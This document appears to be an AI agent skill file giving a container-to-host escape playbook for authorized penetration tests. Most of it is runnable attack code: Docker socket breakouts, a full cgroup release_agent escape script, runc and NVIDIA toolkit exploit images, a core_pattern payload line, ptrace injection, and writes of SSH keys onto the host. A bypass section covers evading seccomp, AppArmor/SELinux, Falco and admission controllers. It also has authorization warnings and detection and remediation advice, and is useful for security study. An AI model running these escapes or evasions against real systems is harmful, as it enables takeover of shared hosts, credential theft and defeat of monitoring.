---
name: godmode-container-escape
description: "Container-to-host escape for authorized container, Kubernetes node, and CI-runner assessments: enumerate the container (amicontained, deepce, capsh), then exploit privileged containers, a mounted Docker/containerd socket, dangerous capabilities (CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_DAC_READ_SEARCH), hostPath / host-mount exposure, cgroup-v1 release_agent abuse (CVE-2022-0492), runc breakouts (CVE-2019-5736 /proc/self/exe, Leaky Vessels CVE-2024-21626 WORKDIR fd leak, Nov-2025 procfs-write trio CVE-2025-31133/52565/52881), NVIDIA Container Toolkit escapes (NVIDIAScape CVE-2025-23266), and host kernel exploits reachable from the container. Load when you have code execution inside a container and need to reach the host, or when triaging container isolation."
version: "1.2.0"
last_verified: "2026-12-25"
category: container
surface: "Linux container runtime (Docker / containerd / CRI-O)"
severity: critical
difficulty: advanced
triggers:
  - "container escape"
  - "docker breakout"
  - "escape from container to host"
  - "privileged container"
  - "mounted docker.sock"
  - "cap_sys_admin escape"
  - "runc exploit"
  - "release_agent cgroup escape"
  - "am i in a container"
tags:
  - container
  - docker
  - escape
  - privilege-escalation
  - runc
mitre:
  - T1611
  - T1610
  - T1068
cwe:
  - CWE-269
  - CWE-250
  - CWE-668
owasp:
  - "A05:2021"
capec:
  - CAPEC-233
tools:
  - amicontained
  - deepce
  - capsh
  - nsenter
  - kubeletctl
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-kubernetes
  - godmode-cicd-pipeline
  - godmode-rce
authorization: required
sources:
  - title: "HackTricks — Docker Breakout / Privilege Escalation"
    url: "https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation"
    kind: research
  - title: "Snyk — CVE-2024-21626: runc process.cwd & leaked fds container breakout (Leaky Vessels)"
    url: "https://snyk.io/blog/cve-2024-21626-runc-process-cwd-container-breakout/"
    date: "2024-01"
    kind: research
  - title: "Palo Alto Unit 42 — Breaking Docker via runc: Explaining CVE-2019-5736"
    url: "https://unit42.paloaltonetworks.com/breaking-docker-via-runc-explaining-cve-2019-5736/"
    date: "2019-02"
    kind: research
  - title: "Palo Alto Unit 42 — CVE-2022-0492: Privilege Escalation and Container Escape via cgroups v1"
    url: "https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/"
    date: "2022-03"
    kind: research
  - title: "Red Hat — RHSB-2024-001 Leaky Vessels (CVE-2024-21626)"
    url: "https://access.redhat.com/security/vulnerabilities/RHSB-2024-001"
    date: "2024-01"
    kind: advisory
  - title: "Trail of Bits — Understanding Docker container escapes (Felix Wilhelm's release_agent PoC)"
    url: "https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/"
    date: "2019-07-19"
    kind: research
  - title: "CVE-2025-52881 — runc misdirected procfs writes (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-52881"
    date: "2025-11"
    kind: cve
  - title: "Aqua Security — Threat Alert: Container Escape (release_agent)"
    url: "https://www.aquasec.com/blog/threat-alert-container-escape/"
    kind: research
  - title: "amicontained — container introspection tool"
    url: "https://github.com/genuinetools/amicontained"
    kind: tool
  - title: "deepce — Docker Enumeration, Escalation of Privileges and Container Escapes"
    url: "https://github.com/stealthcopter/deepce"
    kind: tool
  - title: "CNCF — runc container breakout vulnerabilities: a technical overview (CVE-2025-31133/52565/52881)"
    url: "https://www.cncf.io/blog/2025/11/28/runc-container-breakout-vulnerabilities-a-technical-overview/"
    date: "2025-11"
    kind: research
  - title: "Sysdig — Three runc container escape vulnerabilities (Nov 2025)"
    url: "https://sysdig.com/blog/runc-container-escape-vulnerabilities"
    date: "2025-11"
    kind: research
  - title: "Ubuntu — USN-7851-1: runC vulnerabilities"
    url: "https://ubuntu.com/security/notices/USN-7851-1"
    date: "2025-11"
    kind: advisory
  - title: "Wiz — NVIDIAScape: NVIDIA Container Toolkit container escape (CVE-2025-23266)"
    url: "https://www.wiz.io/blog/nvidia-ai-vulnerability-cve-2025-23266-nvidiascape"
    date: "2025-07"
    kind: research
---

# Container Escape — Container-to-Host Breakout Methodology

A container is a kernel-namespaced process, not a VM. Isolation depends entirely on namespaces, cgroups, capabilities, seccomp/AppArmor, and what the operator mounted in. Escape almost always comes down to one of three root causes: the container was given too much (privileged, capabilities, host mounts), the host handed in a powerful socket or device, or a runtime/kernel bug lets a namespaced process touch host state. This skill takes you from "I have a shell in a container" to "I have root on the host."

> **Authorization:** Escaping to the host crosses a trust boundary and can affect every workload on that node. Only do this inside a written, authorized scope, and confirm that node/host compromise is in scope (it often is *not* in a shared-cluster bug bounty). Prefer read-only proof of host access over persistence. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Confirm you are containerized and how.** Fingerprint runtime, capabilities, seccomp, user namespace, and mounts.
2. **Inventory the easy wins first** (ranked by reliability): `--privileged`, mounted container socket, hostPath/host mounts, `CAP_SYS_ADMIN`/`CAP_SYS_PTRACE`/`CAP_DAC_READ_SEARCH`, host PID/network namespace.
3. **If none present, look at the runtime version** for runc/BuildKit CVEs (CVE-2019-5736, Leaky Vessels CVE-2024-21626).
4. **Last resort: host kernel exploit** reachable through the container's syscall surface (seccomp permitting).
5. **Prove host access safely** (read a host-only file, show `nsenter` into host PID 1), document the exact primitive, then remediate.

---

## Reconnaissance & Surface Mapping

Enumerate before you fire anything. The enumeration *is* the exploit selection.

```bash
# Are we containerized, and under what runtime?
cat /proc/1/cgroup                 # docker/kubepods/containerd paths reveal orchestration
ls -la /.dockerenv 2>/dev/null     # classic Docker marker
cat /proc/self/status | grep -i cap  # CapEff/CapBnd bitmask = effective capabilities
cat /proc/self/status | grep Seccomp # Seccomp: 2 = filtered, 0 = none (big deal)

# Decode capabilities into names
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}')
# CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_DAC_READ_SEARCH, CAP_SYS_MODULE = escape-grade

# Automated introspection
amicontained                       # runtime, caps, seccomp, namespace view in one shot
./deepce.sh                        # enumerates sockets, mounts, caps, known escapes, auto-exploits

# What is mounted in from the host?
mount | grep -Ei 'docker.sock|containerd|hostpath|/host|/proc|/var/run'
cat /proc/mounts | grep -v -E 'proc|sys|cgroup|tmpfs|overlay|mqueue|shm'
findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS

# Namespaces shared with the host?
ls -la /proc/1/ns/                 # compare inode numbers with the host if observable
ip addr                            # host network namespace? (hostNetwork: true)
ps aux                             # host PID namespace exposes host processes (hostPID: true)
```

**Decision tree from enumeration:**

| Observation | Escape path | Section |
|---|---|---|
| `/var/run/docker.sock` present & writable | Spawn privileged host container | Mounted socket |
| `--privileged` / `CapEff` has most caps | release_agent, device access, kernel modules | Privileged / release_agent |
| `CAP_SYS_ADMIN` only | mount cgroup → release_agent (CVE-2022-0492 if userns) | release_agent |
| `CAP_SYS_PTRACE` + `hostPID:true` | inject into a host process | ptrace host |
| `CAP_DAC_READ_SEARCH` | `open_by_handle_at` host file read (Shocker) | DAC_READ_SEARCH |
| hostPath `/` or `/etc`, `/root` mounted | write authorized_keys/cron directly | Host mounts |
| none of the above | runc/BuildKit CVE, then kernel exploit | Runtime CVEs |

---

## Exploitation

### Mounted container socket (most common, highest reliability)

A mounted `docker.sock` (or containerd `containerd.sock`) is root-on-host by design — the daemon runs as root and will create any container you ask for, including one that mounts the host root.

```bash
# Confirm the socket responds
curl -s --unix-socket /var/run/docker.sock http://localhost/version

# If the docker CLI is present:
docker -H unix:///var/run/docker.sock run -v /:/host --rm -it alpine chroot /host sh
# -> you are now root in the host filesystem

# CLI-less: raw API to create a container that mounts / and writes a host file
# (use an authorized, harmless proof — e.g. read /etc/hostname, never credentials or a destructive write)
curl -s -XPOST --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"]}}' \
  http://localhost/containers/create
```

For containerd, use `ctr` against the socket; for CRI, `crictl`. The principle is identical: the socket is a control plane for root-level container creation.

### Privileged container — cgroup-v1 `release_agent`

A `--privileged` container (or any container with `CAP_SYS_ADMIN`) can mount a cgroup hierarchy and abuse the `release_agent` — a host-side binary the kernel runs **as root on the host** when the last process in a cgroup exits. This is the canonical CAP_SYS_ADMIN escape.

```bash
# 0. cgroup v1 only (stat -fc %T /sys/fs/cgroup prints tmpfs). Needs CAP_SYS_ADMIN + mount allowed.
# 1. Mount a cgroup v1 controller we control (rdma; use memory if rdma is absent)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x

# 2. Ask the kernel to run release_agent when cgroup x empties
echo 1 > /tmp/cgrp/x/notify_on_release

# 3. The container's root as seen from the host = the overlay upperdir listed in /etc/mtab
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)
orig_agent=$(cat /tmp/cgrp/release_agent)          # usually empty; restore it in teardown
echo "$host_path/cmd" > /tmp/cgrp/release_agent    # host path of our /cmd

# 4. Harmless proof script. $host_path is expanded NOW, so the host writes into the
#    container's upperdir, which shows up inside the container as /output.
printf '#!/bin/sh\nid > %s/output\nhostname >> %s/output\n' "$host_path" "$host_path" > /cmd
chmod +x /cmd

# 5. Trigger: a short-lived shell joins cgroup x and exits, emptying it
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1; cat /output     # uid=0(root) plus the HOST's hostname = code ran on the host as root

# 6. Teardown: restore the hierarchy-wide release_agent and remove the artifacts
echo "$orig_agent" > /tmp/cgrp/release_agent
rm -f /cmd /output; rmdir /tmp/cgrp/x; umount /tmp/cgrp; rmdir /tmp/cgrp
```

Technique by Felix Wilhelm (tweeted 2019-07-17), explained step by step by Trail of Bits (2019-07-19). The proof writes only `id` and `hostname` output; never read or copy host credential files such as `/etc/shadow`.

**CVE-2022-0492** lets this work even without a privileged container: before the fix the kernel missed a `CAP_SYS_ADMIN`-in-initial-user-namespace check on `release_agent`, so an *unprivileged* container that can `unshare -UrmC` a new user+mount namespace could reach the same primitive. Check kernel version against the advisory; it is fixed in patched 5.x kernels.

### runc `/proc/self/exe` overwrite — CVE-2019-5736

When `docker exec`/`runc exec` enters a container, the host `runc` binary is briefly reachable from inside via `/proc/self/exe`. By making a container binary a shebang pointing at `#!/proc/self/exe`, you trick runc into executing itself, grab a write handle to it via `/proc/[pid]/exe` after it drops the non-dumpable flag on `execve`, and overwrite the **host** runc binary — executed as root on the next container start.

```bash
# Requires root INSIDE the container and that an admin runs `docker exec` into it afterward.
# Overwrite an in-container binary with a shebang that points at runc:
printf '#!/proc/self/exe\n' > /bin/sh   # (lab example; real PoC races the fd open-for-write)
# Public PoCs: Frichetten/CVE-2019-5736-PoC — study before use, it overwrites the host runc.
```

OPSEC: this *modifies the host runc binary* — destructive and detectable. Use only with explicit approval; prefer demonstrating the primitive in a lab. Fixed by runc copying itself into a memfd on start.

### Leaky Vessels — CVE-2024-21626 (runc WORKDIR fd leak)

runc ≤ 1.1.11 leaks an open file descriptor to the host filesystem into the container. If an image's `WORKDIR` is set to a path under that leaked descriptor (e.g. `WORKDIR /proc/self/fd/7`), the container's process starts with its working directory **in the host mount namespace**, giving direct read/write to the host root from an otherwise-normal container.

```dockerfile
# Malicious image shape (authorized test image only)
FROM alpine
WORKDIR /proc/self/fd/8   # the leaked fd resolves into the host fs during setup
# a build/run step then reads ../../../etc/hostname from the host root (harmless marker)
```

```bash
# At runtime, enumerate the leaked fd from inside and walk up to host root:
ls -la /proc/self/fd/
cat /proc/self/fd/<n>/../../../../etc/hostname   # host file via the leaked descriptor
```

Fixed in runc 1.1.12 (verify the running version: `runc --version` on the node, or infer from the host package). Sibling Leaky Vessels bugs affect BuildKit/buildx (CVE-2024-23651/23652/23653) at image *build* time.

### runc procfs-write trio — CVE-2025-31133 / 52565 / 52881 (Nov 2025)

Three Aleksa Sarai-disclosed runc bugs (fixed in **runc 1.2.8 / 1.3.3 / 1.4.0-rc.3**) all share one primitive: a container-controlled symlink races runc's bind-mount setup so that a write runc intends for a benign device lands on a sensitive `/proc` file instead — most dangerously `/proc/sys/kernel/core_pattern` (→ host code execution when a process crashes) or `/proc/sysrq-trigger`.

| CVE | Bind target runc trusts | Abuse |
|---|---|---|
| **CVE-2025-31133** | masked-path mount over `/dev/null` | swap `/dev/null` for a symlink → masked `/proc` path is bind-mounted writable |
| **CVE-2025-52565** | `/dev/console` (`/dev/pts/$n`) setup | replace `/dev/pts/$n` with a symlink into `/proc` before runc mounts it |
| **CVE-2025-52881** | runc's own `/proc` writes (incl. LSM-label writes) | a racing container with shared mounts redirects them to other procfs files; the earlier CVE-2019-19921 mitigation only checked that LSM-label writes land on procfs, so the AppArmor/SELinux label may never be applied (per the CVE record); also reachable from a Dockerfile via `docker buildx build` |

```bash
# These trigger at CONTAINER CREATION, not exec — exploitable via a crafted image/compose:
#   custom mount configs, Dockerfile `RUN --mount=...`, or a malicious OCI config.
# Concept (authorized test image): inside the container, pre-create the racing symlink so that
# the path runc mounts resolves to /proc/sys/kernel/core_pattern, then write a host handler:
#   echo '|/proc/%P/root/payload' > <mapped-procfs>/sys/kernel/core_pattern
# and crash any process -> host runs payload as root. Study the Sysdig/CNCF PoCs before use.
runc --version   # <1.2.8, <1.3.3, or 1.4.0-rc.1/rc.2 = vulnerable
```

OPSEC: **do not count on SELinux/AppArmor for a 52881 target** (the label write itself can be redirected) — patching runc is the only reliable fix. See [`arsenal.md`](arsenal.md) for the full symlink-race walkthrough and [`bypasses.md`](bypasses.md) for the LSM-bypass note.

### NVIDIA Container Toolkit — NVIDIAScape CVE-2025-23266 (GPU/AI nodes)

On GPU/AI workloads using the NVIDIA Container Toolkit (NCT ≤ 1.17.7), a misconfigured OCI `createContainer` hook runs with host privileges and honours `LD_PRELOAD` from the image's own environment, so a **three-line Dockerfile** escapes to the host. Wiz estimated ~37% of GPU-enabled environments exposed; reported at Pwn2Own Berlin (May 2025), fixed in **NCT 1.17.8 / GPU Operator 25.3.1**. Related: CVE-2024-0132 (original, incompletely patched) and the CVE-2025-23359 TOCTOU follow-up.

```dockerfile
# Authorized test image shape — the hook executes the preloaded lib on the HOST
FROM busybox
ENV LD_PRELOAD=/proc/self/cwd/poc.so
# poc.so's constructor runs with host privileges during createContainer hook setup
```

### CAP_SYS_PTRACE + hostPID — inject into a host process

With `CAP_SYS_PTRACE` and the host PID namespace shared (`hostPID: true`), you can attach to a host-side process and inject shellcode, inheriting its (often root) context on the host.

```bash
ps -ef                              # host processes visible
# attach to a host root process and run code in its context (gdb / custom ptrace injector)
gdb -p <host_root_pid> -batch -ex 'call (int)system("id > /tmp/proof")'
```

### CAP_DAC_READ_SEARCH — Shocker-style host file read

`CAP_DAC_READ_SEARCH` bypasses file read permission checks and enables `open_by_handle_at()`, letting you brute-force host inode handles and read arbitrary host files (classic "Shocker" exploit) even without a mount.

### Host mounts (hostPath)

If the host filesystem is mounted in (very common via Kubernetes `hostPath`), skip exploits entirely — write directly:

```bash
# e.g. /host is the node root
echo 'ssh-ed25519 AAAA...authorized-test-key' >> /host/root/.ssh/authorized_keys  # gated
# or drop a reversible cron proof / read a node-only file as evidence
cat /host/etc/kubernetes/admin.conf 2>/dev/null   # cluster-admin kubeconfig on control plane
```

### Host kernel exploit (last resort)

If nothing above applies, the remaining surface is the host kernel via syscalls the container's seccomp profile still allows. Check `Seccomp: 2` and the allowed syscall set, match the kernel version to a local-privesc CVE (e.g. Dirty Pipe CVE-2022-0847, nf_tables CVE-2024-1086), and run it — kernel exploitation escapes the namespace because the kernel is shared. This is noisy and can panic the host; treat as high-risk.

---

## Command Arsenal

The blocks above cover the common path. The **full, copy-paste arsenal** — exhaustive enumeration (amicontained/deepce/capsh/kdigger, cgroup-v1-vs-v2 detection, namespace-inode comparison, device/mount discovery), the complete socket-abuse set (Docker REST API, containerd `ctr`, CRI `crictl`, Podman), the full `release_agent` escape for cgroup v1 **and** the cgroup-v2 variants, every capability primitive (`CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_DAC_READ_SEARCH`/Shocker, `CAP_SYS_MODULE`, `CAP_DAC_OVERRIDE`), per-CVE runc/BuildKit/NVIDIA walkthroughs, hostPath/host-mount harvesting, `nsenter` host-PID-1 entry, and the kernel-LPE selection matrix — is in [`arsenal.md`](arsenal.md). Load it when you need the exhaustive set for a specific capability, socket, or CVE.

Minimum high-signal set:
```bash
# triage in one screen
cat /proc/1/cgroup; grep -E 'Cap(Eff|Bnd)|Seccomp' /proc/self/status; ls -la /.dockerenv /run/.containerenv 2>/dev/null
capsh --decode=$(grep CapEff /proc/self/status|awk '{print $2}')          # name the caps
mount|grep -Ei 'docker.sock|containerd.sock|/host|hostpath'; ls -la /var/run/docker.sock 2>/dev/null
# fastest wins (in order of reliability)
docker -H unix:///var/run/docker.sock run -v /:/host --rm -it alpine chroot /host sh   # socket
nsenter -t 1 -m -u -i -n -p -- id                                                      # shared host ns + caps
ls /proc/self/fd/ && cat /proc/self/fd/<n>/../../../etc/hostname                        # Leaky Vessels leaked fd
```

## Bypass Playbook

Container escapes often have to defeat a hardening layer, not just an isolation boundary. Each defense below maps to its evasion and the observable it leaves; the **full playbook** (seccomp-profile gap analysis, AppArmor/SELinux-aware primitive selection, Falco/Tetragon rule evasion, rootless-vs-userns reasoning, PSA/admission-controller bypass at concept level) is in [`bypasses.md`](bypasses.md).

- **Default seccomp (`Seccomp: 2`)** blocks `mount`, `ptrace`, `open_by_handle_at`, `unshare`, `keyctl` — most classic escapes. *Bypass:* pick a primitive whose syscalls survive the profile (socket abuse and hostPath writes use no blocked syscall), or look for a custom/`unconfined` profile. *Observable:* a blocked syscall returns `EPERM` and is audit-logged.
- **AppArmor/SELinux** confine file/mount access. *Bypass:* **CVE-2025-52881 redirects runc's own writes and ignores LSM labels** — the one chain where AppArmor/SELinux explicitly do not help; otherwise look for `unconfined`/`privileged` pods. *Observable:* LSM denials in `dmesg`/`audit.log`.
- **cgroup v2 hosts** have no `release_agent`. *Bypass:* use `/sys/fs/cgroup` delegation or a different primitive; check `/sys/fs/cgroup/cgroup.controllers` first. *Observable:* cgroup mount attempts from inside a container.
- **Pod Security Admission `restricted` / OPA Gatekeeper / Kyverno** block `privileged`, `hostPath`, `hostPID`, added caps at admission. *Bypass (concept):* find a workload already granted an exception, a mutating webhook that re-adds privilege, or an unguarded namespace; exploit the pod you were given rather than creating one. *Observable:* admission-webhook denials in the API audit log.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-11 | **runc procfs-write trio — CVE-2025-31133 / 52565 / 52881** symlink-race redirects a runc bind-write onto `/proc/sys/kernel/core_pattern` etc. → host root; 52881 can redirect runc's LSM-label writes | runc ≤ 1.2.7 / 1.3.0-rc.1–1.3.2 / 1.4.0-rc.1–rc.2 (fixed 1.2.8, 1.3.3, 1.4.0-rc.3) | Triggered at container *creation* (custom mounts, `RUN --mount`); CNCF/Sysdig; USN-7851-1 |
| 2025-07 | **NVIDIAScape — CVE-2025-23266** NVIDIA Container Toolkit `createContainer` OCI hook honours image `LD_PRELOAD` → 3-line-Dockerfile host escape | NCT ≤ 1.17.7 / GPU Operator < 25.3.1 | ~37% of GPU envs exposed; Pwn2Own Berlin; fixed NCT 1.17.8 (Wiz); see also CVE-2024-0132 / CVE-2025-23359 |
| 2024-01 | **Leaky Vessels — CVE-2024-21626** runc WORKDIR fd leak → container starts with cwd in host namespace | runc ≤ 1.1.11 (Docker/K8s/containerd) | Fixed 1.1.12. Snyk / Red Hat RHSB-2024-001 |
| 2024-01 | **Leaky Vessels — CVE-2024-23651/23652/23653** BuildKit/buildx build-time escapes | Moby BuildKit < 0.12.5 | Build-time, not runtime; Snyk |
| 2022-03 | **CVE-2022-0492** cgroup-v1 release_agent escape from *unprivileged* container (missing cap check) | Linux < patched 5.x, cgroup v1 | Unit 42; needs userns + cgroup mount |
| 2019-02 | **CVE-2019-5736** runc `/proc/self/exe` host-binary overwrite | runc before 1.0-rc7 fix | Destructive; Unit 42; needs root-in-container + exec |
| ongoing | **Mounted docker.sock / containerd.sock** = instant root on host | any container with the socket bind-mounted | Highest-reliability path; HackTricks |
| ongoing | **Dirty Pipe (CVE-2022-0847), nf_tables (CVE-2024-1086)** host kernel LPE from container | shared vulnerable host kernel | seccomp must allow the needed syscalls |

Always confirm the running runtime/kernel version against the vendor advisory before claiming a CVE applies — do not cite from memory.

---

## Proving Impact (Safe PoC)

- **Read, don't wreck.** Prove host reach by reading a node-only artifact (`/etc/hostname`, `/etc/kubernetes/admin.conf`, a host-only file the client planted) and screenshotting it with context.
- **Show the primitive, not persistence.** `nsenter -t 1 -m -u -i -n -p -- id` (with the right caps) demonstrating PID 1's namespace, or a single `id > /tmp/proof_$(hostname)` written to host, is enough.
- **Gate anything irreversible.** Overwriting host runc (CVE-2019-5736), kernel exploits that can panic, and SSH-key/cron drops are destructive or persistent — get explicit sign-off and clean up.
- Record the exact capability/mount/CVE that enabled the escape; that one line is the whole remediation.

## Detection / Defender View

- **Runtime telemetry (Falco/Tetragon/eBPF):** `mount` of a cgroup from inside a container; writes to `release_agent`, `notify_on_release`; `open_by_handle_at` from a container; a container process touching `/proc/self/exe` or host overlay `upperdir` paths; `nsenter`/`setns` into host namespaces.
- **CVE-2024-21626 signature:** container process whose cwd or an open fd resolves to a path *outside* the container rootfs (host mount namespace) — Datadog/Falco rules exist for the leaked-fd pattern.
- **CVE-2019-5736:** modification of the host `runc` binary; a container binary with a `#!/proc/self/exe` shebang.
- **CVE-2025-31133/52565/52881 (runc trio):** at container *creation*, a mount source that is a symlink resolving into `/proc`; writes to `/proc/sys/kernel/core_pattern` or `/proc/sysrq-trigger` from the runtime context; a crafted image using `RUN --mount`/custom OCI mounts. Note 52881 can stop the LSM label from being applied, so rely on runtime-behaviour (Falco/Tetragon) and runc version, not LSM denials.
- **CVE-2025-23266 (NVIDIAScape):** images that set `LD_PRELOAD`/`NVIDIA_*` envs pointing at in-image libraries; the NVIDIA `createContainer` hook spawning unexpected child processes on GPU nodes.
- **Config/audit:** inventory running containers for `--privileged`, added capabilities, `hostPID/hostNetwork/hostPath`, and socket bind-mounts; alert on new privileged pods.
- **Hunt:** unexpected root processes on nodes spawned via release_agent; host files modified by container UIDs; cgroup mounts in container audit logs.

## Remediation

- **Never mount the container socket into a workload.** If a container must talk to Docker, use a brokered, least-privilege API proxy — not the raw socket.
- **Drop capabilities to the minimum.** `--cap-drop=ALL` then add back only what's needed; never grant `SYS_ADMIN`, `SYS_PTRACE`, `SYS_MODULE`, `DAC_READ_SEARCH` unless unavoidable. Avoid `--privileged`.
- **Enable seccomp (default profile) and AppArmor/SELinux.** The default seccomp profile blocks `open_by_handle_at`, `mount`, `ptrace`, and the syscalls most escapes need.
- **Run as non-root** (`USER` in image, `runAsNonRoot: true`, drop setuid) and enable **user namespaces** so container root ≠ host root.
- **Patch the runtime.** runc ≥ **1.2.8 / 1.3.3 / 1.4.0-rc.3** (Nov-2025 procfs-write trio) and ≥ 1.1.12 (Leaky Vessels); NVIDIA Container Toolkit ≥ **1.17.8** / GPU Operator ≥ 25.3.1 (NVIDIAScape) on GPU nodes; current Docker/containerd; keep the host kernel patched (Dirty Pipe, nf_tables). Do **not** rely on SELinux/AppArmor against CVE-2025-52881 — only the runc patch fixes it.
- **Kubernetes:** enforce Pod Security Admission `restricted`, forbid `hostPath`/`hostPID`/`hostNetwork`/privileged via policy (Kyverno/OPA Gatekeeper), set `allowPrivilegeEscalation: false` and a read-only root fs.

## Engagement Cheatsheet

```bash
# 1. Am I contained, and with what?
cat /proc/1/cgroup; capsh --decode=$(grep CapEff /proc/self/status|awk '{print $2}'); amicontained
# 2. Easy wins
mount | grep -Ei 'docker.sock|hostpath|/host'; ls -la /var/run/docker.sock
# 3. Socket -> root
docker -H unix:///var/run/docker.sock run -v /:/host --rm -it alpine chroot /host sh
# 4. CAP_SYS_ADMIN -> release_agent (see full block above)
# 5. runc version check for CVE-2024-21626 / CVE-2019-5736
# 6. Prove: read /host/etc/hostname or node kubeconfig; document primitive; remediate
```

## Pitfalls & OPSEC

- `release_agent` requires cgroup **v1**; pure cgroup-v2 hosts need a different path (check `/sys/fs/cgroup/cgroup.controllers`).
- The `perdir=`/`upperdir` host path must be correct or release_agent runs nothing — verify the overlay mount source.
- CVE-2019-5736 overwrites the host runc binary (destructive, loud) and needs an admin to `exec` in afterward — not a quiet technique.
- Kernel exploits can panic the node and take down every pod on it — never run against production without explicit, scheduled approval.
- Default seccomp blocks most primitives; if `Seccomp: 2`, confirm the specific syscall is allowed before relying on an exploit.
- `amicontained`/`deepce` touch many files and are easy to flag — stage them deliberately on monitored engagements.

## Key References

- CWE-269 (improper privilege mgmt), CWE-250 (execution with unnecessary privileges), CWE-668; OWASP A05:2021; CAPEC-233; ATT&CK T1611 (escape to host), T1610, T1068.
- HackTricks — Docker Breakout / Privilege Escalation — https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation
- Snyk — CVE-2024-21626 Leaky Vessels — https://snyk.io/blog/cve-2024-21626-runc-process-cwd-container-breakout/
- Red Hat RHSB-2024-001 (Leaky Vessels) — https://access.redhat.com/security/vulnerabilities/RHSB-2024-001
- Unit 42 — CVE-2019-5736 (runc) — https://unit42.paloaltonetworks.com/breaking-docker-via-runc-explaining-cve-2019-5736/
- Unit 42 — CVE-2022-0492 (cgroups v1) — https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/
- Trail of Bits — Understanding Docker container escapes (2019-07-19) — https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/
- CVE-2025-52881 record — https://www.cve.org/CVERecord?id=CVE-2025-52881
- Aqua Security — Container Escape (release_agent) — https://www.aquasec.com/blog/threat-alert-container-escape/
- CNCF — runc breakout technical overview (CVE-2025-31133/52565/52881) — https://www.cncf.io/blog/2025/11/28/runc-container-breakout-vulnerabilities-a-technical-overview/ ; Sysdig — runc container escapes — https://sysdig.com/blog/runc-container-escape-vulnerabilities ; Ubuntu USN-7851-1 — https://ubuntu.com/security/notices/USN-7851-1
- Wiz — NVIDIAScape (CVE-2025-23266) — https://www.wiz.io/blog/nvidia-ai-vulnerability-cve-2025-23266-nvidiascape
- Tools: amicontained — https://github.com/genuinetools/amicontained ; deepce — https://github.com/stealthcopter/deepce
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full enumeration + per-path/per-CVE escape commands), [`bypasses.md`](bypasses.md) (seccomp/LSM/PSA-admission/Falco evasion).
